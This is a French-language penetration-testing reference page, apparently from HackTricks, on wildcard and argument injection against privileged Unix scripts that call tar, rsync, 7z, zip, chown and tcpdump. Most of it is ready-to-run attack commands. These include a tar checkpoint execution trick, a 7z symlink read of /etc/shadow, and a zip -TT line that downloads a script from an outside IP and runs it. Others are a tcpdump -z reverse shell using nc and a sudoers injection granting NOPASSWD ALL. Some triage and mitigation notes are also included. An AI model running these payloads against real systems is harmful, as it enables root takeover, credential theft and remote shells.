# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Astuces avec les jokers et les options

{{#include ../../banners/hacktricks-training.md}}

> L’**injection d’arguments** par joker (aussi appelé *glob*) se produit lorsqu’un script privilégié exécute un binaire Unix tel que `tar`, `chown`, `rsync`, `zip`, `7z`, … avec un joker non protégé, comme `*`.  
> Comme l’interpréteur de commandes développe le joker **avant** d’exécuter le binaire, un attaquant capable de créer des fichiers dans le répertoire de travail peut fabriquer des noms de fichiers commençant par `-`, afin qu’ils soient interprétés comme des **options plutôt que comme des données**, ce qui permet d’introduire des options arbitraires, voire des commandes.<sup>[[6]](#references)</sup>
> Cette page rassemble des primitives utiles et des recherches récentes jusqu’en 2026.

Pour découvrir les tâches privilégiées, consultez [cron et les minuteries systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Pour l’exposition spécifique des démons rsync, consultez [les tests d’intrusion de rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Vous pouvez **copier le propriétaire/groupe ou les bits d’autorisation d’un fichier de référence** en détournant l’option `--reference` lorsqu’un nom de fichier ressemblant à une option est développé par un joker.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Lorsque root exécute ensuite une commande telle que :

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

L’option développée `--reference=.drf.php` prend le pas sur le propriétaire ou le mode explicitement indiqué, ce qui fait hériter aux fichiers correspondants les métadonnées de `.drf.php` (et, avec la configuration ci-dessus, les rend inscriptibles par l’attaquant).<sup>[[6]](#references)</sup>

Examinez l’ensemble de l’assistant privilégié, pas uniquement sa ligne `chown`. Un changement de propriétaire peut effacer les bits set-user-ID ou set-group-ID ; [POSIX laisse le cas privilégié à la discrétion de l’implémentation](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Un `chmod` exécuté plus tard dans la même tâche peut rétablir ces bits sur les fichiers sélectionnés auparavant et modifier le résultat. Vérifiez l’ordre réel des commandes, le répertoire de glob modifiable, le comportement concernant les fichiers et les liens affectés, le propriétaire et le mode obtenus, ainsi que la prise en charge du set-user-ID par le système de fichiers avant de considérer cela comme une voie d’élévation de privilèges par exécution. Si l’assistant est illisible, ces étapes restent inconnues.

*PoC et outil* : [`wildpwn`](https://github.com/localh0t/wildpwn) (attaque combinée).<sup>[[7]](#references)</sup>
Voir également l’article classique de DefenseCode pour plus de détails.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` dans un script privilégié

Examinez tout script exécuté par root qui copie depuis un répertoire de travail choisi par son appelant, à l’aide d’un glob nu, par exemple `cp .version * /etc/app/staged/`, lorsqu’un utilisateur moins privilégié peut y créer des noms de fichiers. GNU `cp` peut interpréter comme une option un nom de fichier commençant par un tiret développé à partir de `*`. Son option `--preserve=mode` peut conserver les bits de mode de la source lors de la création d’une copie, et `--target-directory` peut modifier la destination de la copie. Pour confirmer l’un ou l’autre de ces effets, il faut vérifier la branche exacte du script, l’état de la destination, les privilèges effectifs, la politique du système de fichiers et le comportement de GNU `cp` ; le texte d’une règle sudo ou d’un script ne prouve pas à lui seul une élévation de privilèges. Préfixer les opérandes par `./` ou terminer l’analyse des options par `--` empêche cette interprétation des noms commençant par un tiret avec GNU `cp` ([FAQ GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [manuel de `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Exécutez des commandes arbitraires en détournant la fonctionnalité de **point de contrôle** de GNU tar et ses actions associées.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Une fois que root exécute, par exemple, `tar -czf /root/backup.tgz *`, `shell.sh` est exécuté avec les privilèges de root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Cas particulier de bsdtar / du compresseur macOS

Le `tar` par défaut des versions récentes de macOS (basé sur `libarchive`) ne fournit *pas* l’interface `--checkpoint` de GNU tar, mais bsdtar documente **--use-compress-program** pour sélectionner un compresseur externe.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Lorsqu’un script privilégié exécute `tar -cf backup.tar *`, cela sélectionne `sh` via le `PATH` de la victime, et bsdtar le lance comme compresseur.<sup>[[11]](#references)</sup> Cela prouve l’injection d’options, mais ne constitue pas, à elle seule, un mécanisme fiable d’exécution de commandes arbitraires : un nom de fichier créé par expansion de joker ne peut pas contenir `/`, et bsdtar fournit les données de l’archive plutôt qu’une commande shell choisie par l’attaquant. L’exécution de code nécessite en outre un exécutable contrôlable résolu via `PATH` ou un autre canal d’arguments permettant de désigner un programme utile.

---

## rsync

`rsync` permet de remplacer le shell distant ou le binaire distant au moyen d’options de ligne de commande telles que `-e` et `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Si root archive ensuite le répertoire avec `rsync -az * backup:/srv/`, l’option injectée peut lancer un shell via le mécanisme de shell distant.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC* : [`wildpwn`](https://github.com/localh0t/wildpwn) (mode `rsync`).

---

## 7-Zip / 7z / 7za

Même lorsque le script privilégié préfixe *par précaution* le joker avec `--` (pour empêcher l’analyse des options), l’interface en ligne de commande de 7-Zip accepte des **fichiers de liste** lorsque le nom de fichier est préfixé par `@`. En combinant cela avec un lien symbolique, vous pouvez *exfiltrer des fichiers arbitraires*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Si root exécute une commande de ce type :

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip tentera de lire `root.txt` (→ `/etc/shadow`) comme un fichier de liste et échouera, en **affichant le contenu sur stderr**.<sup>[[13]](#references)</sup>

Cela fonctionne même avec `-- *`, car l’interface en ligne de commande de 7-Zip accepte explicitement les noms de fichiers ordinaires et les `@listfiles` comme entrées positionnelles ; un nom de fichier littéral tel que `@root.txt` est donc toujours traité de manière spéciale.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Injection de nom d’archive dans Info-ZIP `zip -T`

Une autre vulnérabilité existe lorsqu’un wrapper privilégié **teste une archive nommée par l’attaquant** avec `zip -T`, même si le wrapper transmet ce nom dans un seul argument entre guillemets et ne développe jamais `*`. Les versions Unix concernées d’Info-ZIP interpolent le chemin de l’archive dans la commande utilisée pour lancer le programme de test. Les métacaractères shell présents dans le **nom de fichier** de l’archive — et non dans une entrée de l’archive ni dans une option `-TT` injectée — peuvent alors déclencher une exécution sous l’identité du wrapper.<sup>[[19]](#references)[[20]](#references)</sup>

Vérifiez l’état des correctifs du paquet installé : Debian a corrigé ce problème dans `zip` 3.0-16, et les rétroportages des éditeurs peuvent utiliser une version différente. La version de `zip` pour macOS n’était pas concernée dans le rapport initial.<sup>[[19]](#references)[[21]](#references)</sup>

Dans un répertoire de test temporaire sur une version concernée, cette sonde inoffensive crée une archive dont le nom littéral contient une syntaxe shell, puis demande à `zip -T` de la tester. Le fichier marqueur démontre que la commande de test a été interprétée par un shell ; cela ne **nécessite pas** de contrôler le contenu de l’archive au-delà de la création d’une archive valide.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Noms de fichiers de membres ressemblant à des options

Il existe deux autres primitives pratiques lorsqu’une application transmet à `zip` des noms de fichiers contrôlés par l’utilisateur (via un caractère générique ou en énumérant les noms sans `--`). Elles nécessitent de contrôler les arguments transmis en tant que *membres* , plutôt que le chemin de l’archive.<sup>[[2]](#references)[[3]](#references)</sup>

- Exécution de code à distance via le hook de test : `-T` active le « test d’archive » et `-TT <cmd>` remplace le programme de test par un programme arbitraire (forme longue : `--unzip-command <cmd>`). Si vous pouvez injecter des noms de fichiers commençant par `-`, répartissez les options entre plusieurs noms de fichiers distincts afin que l’analyse des options courtes fonctionne.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Remarques
- N’essayez PAS d’utiliser un nom de fichier unique comme `'-T -TT <cmd>'` : les options courtes sont analysées caractère par caractère et cela échouera. Utilisez des jetons distincts, comme indiqué.<sup>[[3]](#references)</sup>
- Si l’application supprime les barres obliques des noms de fichiers, téléchargez depuis un hôte/IP sans chemin (chemin par défaut `/index.html`) et enregistrez localement avec `-O`, puis exécutez.<sup>[[3]](#references)</sup>
- Vous pouvez déboguer l’analyse avec `-sc` (afficher les arguments argv traités) ou `-h2` (aide détaillée) pour comprendre comment vos jetons sont interprétés.<sup>[[3]](#references)</sup>

Exemple (comportement local avec zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Exfiltration/fuite de données : si la couche web renvoie stdout/stderr de `zip` (cas fréquent avec les enveloppes simplistes), des options injectées comme `--help` ou les erreurs dues à des options incorrectes apparaîtront dans la réponse HTTP, confirmant l’injection de ligne de commande et facilitant l’ajustement de la charge utile.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Autres candidats à l’injection d’options

Lorsqu’une enveloppe avec privilèges développe un caractère générique dans un répertoire accessible en écriture, ces hooks d’options documentés méritent d’être vérifiés.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binaire | Option à exploiter | Effet |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Transmettre une chaîne de commande à un shell |
| `git`   | `-c core.sshCommand=<cmd>` | Utiliser `<cmd>` à la place de SSH pour les opérations Git fetch/push |
| `scp`   | `-S <program>` | Utiliser un programme de connexion alternatif compatible avec SSH |

Ces primitives constituent des vérifications utiles au-delà des classiques *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Rechercher les enveloppes et tâches vulnérables

Des études de cas récentes et des recommandations de détection montrent que l’injection par caractère générique/argv n’est plus seulement un problème de **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Cette même catégorie de vulnérabilités continue d’apparaître dans :

- les fonctionnalités web qui « téléchargent tout sous forme de zip/tar » à partir de répertoires de téléversement contrôlés par un attaquant
- les shells de débogage de fournisseurs/appareils qui exposent une enveloppe **tcpdump** avec des champs de nom de fichier/filtre contrôlés par un attaquant
- les tâches de sauvegarde ou de rotation qui exécutent `tar`, `rsync`, `7z`, `zip`, `chown` ou `chmod` sur des répertoires accessibles en écriture

Commandes de triage utiles (l’invocation de `pspy` utilise les options documentées pour les événements de processus/fichiers et l’intervalle).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Heuristiques rapides :

- `-- *` est une bonne solution pour de nombreux outils GNU, mais **pas** pour `7z`/`7za`, car les `@listfiles` sont analysés séparément.<sup>[[13]](#references)</sup>
- Pour `zip`, recherchez les wrappers qui énumèrent directement les noms de fichiers contrôlés par l’utilisateur ; la séparation des options courtes (`-T` + `-TT <cmd>`) fonctionne toujours même sans glob du shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Pour `tcpdump`, prêtez une attention particulière aux wrappers qui vous permettent de contrôler les **noms des fichiers de sortie**, les **paramètres de rotation** ou les arguments de **relecture des fichiers de capture** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Hooks de rotation de tcpdump (-G/-W/-z) : exécution de code à distance par injection dans argv des wrappers

Lorsqu’un shell restreint ou un wrapper fournisseur construit une ligne de commande `tcpdump` en concaténant des champs contrôlés par l’utilisateur (par exemple, un paramètre « nom de fichier ») sans guillemets ni validation rigoureux, vous pouvez y injecter des options `tcpdump` supplémentaires. La combinaison de `-G` (rotation basée sur le temps), `-W` (limite du nombre de fichiers) et de `-z <cmd>` (commande exécutée après la rotation) permet l’exécution de commandes arbitraires avec les droits de l’utilisateur qui lance tcpdump (souvent root sur les appareils).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Vous pouvez influencer `argv` transmis à `tcpdump` (par exemple, via un wrapper comme `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Le wrapper ne nettoie pas les espaces ni les jetons commençant par `-` dans le champ du nom de fichier.<sup>[[4]](#references)</sup>

PoC classique (exécute un script de shell inversé depuis un chemin accessible en écriture).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` effectue une rotation chaque seconde, et `-W 1` s’arrête après un seul fichier de rotation ; la capture doit recevoir un paquet correspondant avant la rotation.<sup>[[18]](#references)</sup>
- `-z <cmd>` exécute la commande après rotation une fois par rotation et transmet le chemin du fichier de sauvegarde fermé en argument ; vérifiez que le traitement des arguments du script/interpréteur correspond à votre charge utile.<sup>[[18]](#references)</sup>

Variantes sans support amovible :

- Si vous disposez d’un autre mécanisme pour écrire des fichiers (par exemple, un wrapper de commande distinct qui autorise la redirection de sortie), déposez votre script dans un chemin connu et déclenchez `-z /path/script.sh` ; faites en sorte que le script lance lui-même `/bin/sh` si nécessaire.<sup>[[18]](#references)</sup>
- Si un wrapper fournisseur vous permet de choisir le chemin de rotation, vérifiez le contrôle de ce chemin uniquement en combinaison avec une commande après rotation qui interprète son argument de fichier de sauvegarde ; le contrôle du chemin à lui seul n’exécute pas le contenu du fichier.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers : tcpdump avec jokers/arguments supplémentaires → écriture/lecture arbitraire et root

Exemple de mauvaise pratique dans sudoers :<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

La règle laisse plusieurs options disponibles dans l’analyseur documenté de tcpdump :<sup>[[3]](#references)[[18]](#references)</sup>
- Le glob `*` et les motifs permissifs ne contraignent que le premier argument `-w`. `tcpdump` accepte plusieurs options `-w` ; la dernière l’emporte.<sup>[[3]](#references)[[18]](#references)</sup>
- La règle ne fixe pas les autres options, donc `-Z`, `-r`, `-V`, etc. sont autorisées.<sup>[[3]](#references)[[18]](#references)</sup>

Les mécanismes pertinents sont documentés ci-dessous.<sup>[[3]](#references)[[18]](#references)</sup>
- Remplacer le chemin de destination avec un deuxième `-w` (le premier ne sert qu’à satisfaire sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Utiliser une traversée de répertoires dans le premier `-w` pour sortir de l’arborescence restreinte.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Imposer la propriété de sortie avec `-Z root` (crée des fichiers appartenant à root n’importe où).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Écriture structurée PCAP en rejouant une capture conçue à cet effet via `-r`. La sortie de `-w` inclut des en-têtes binaires PCAP ; il ne s’agit donc **pas** d’une écriture générale d’octets arbitraires exacts. Un consommateur de texte tel que sudoers peut néanmoins accepter une ligne de charge utile ultérieure après avoir rejeté l’en-tête comme syntaxe invalide ; vérifiez le comportement de ce consommateur avant de vous fier à cette écriture.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Rejouer une capture PCAP contenant une ligne sudoers intégrée</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Lecture de fichier arbitraire/fuite de secrets avec `-V <file>` (interprète une liste de fichiers de sauvegarde). Les diagnostics d’erreur répètent souvent des lignes, ce qui entraîne une fuite de contenu.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump : injection d’arguments dans Zip menant à une exécution de code à distance + élévation de privilèges via une mauvaise configuration de tcpdump avec sudo](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Chaîne d’exploitation complète](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Détection d’une éventuelle ouverture de shell via injection de caractère générique](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Retour vers le futur : les caractères génériques Unix déchaînés (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Invocation de `chown` de GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Invocation de `chmod` de GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Points de contrôle de GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Manuel de bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Manuel de rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Syntaxe de la ligne de commande 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Manuel de flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Manuel d’OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [Manuel de tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Injection de commande via l’option de test d’Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Divulgation concernant l’injection de commande via l’option de test d’Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - correctif contre l’injection de commandes dans Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
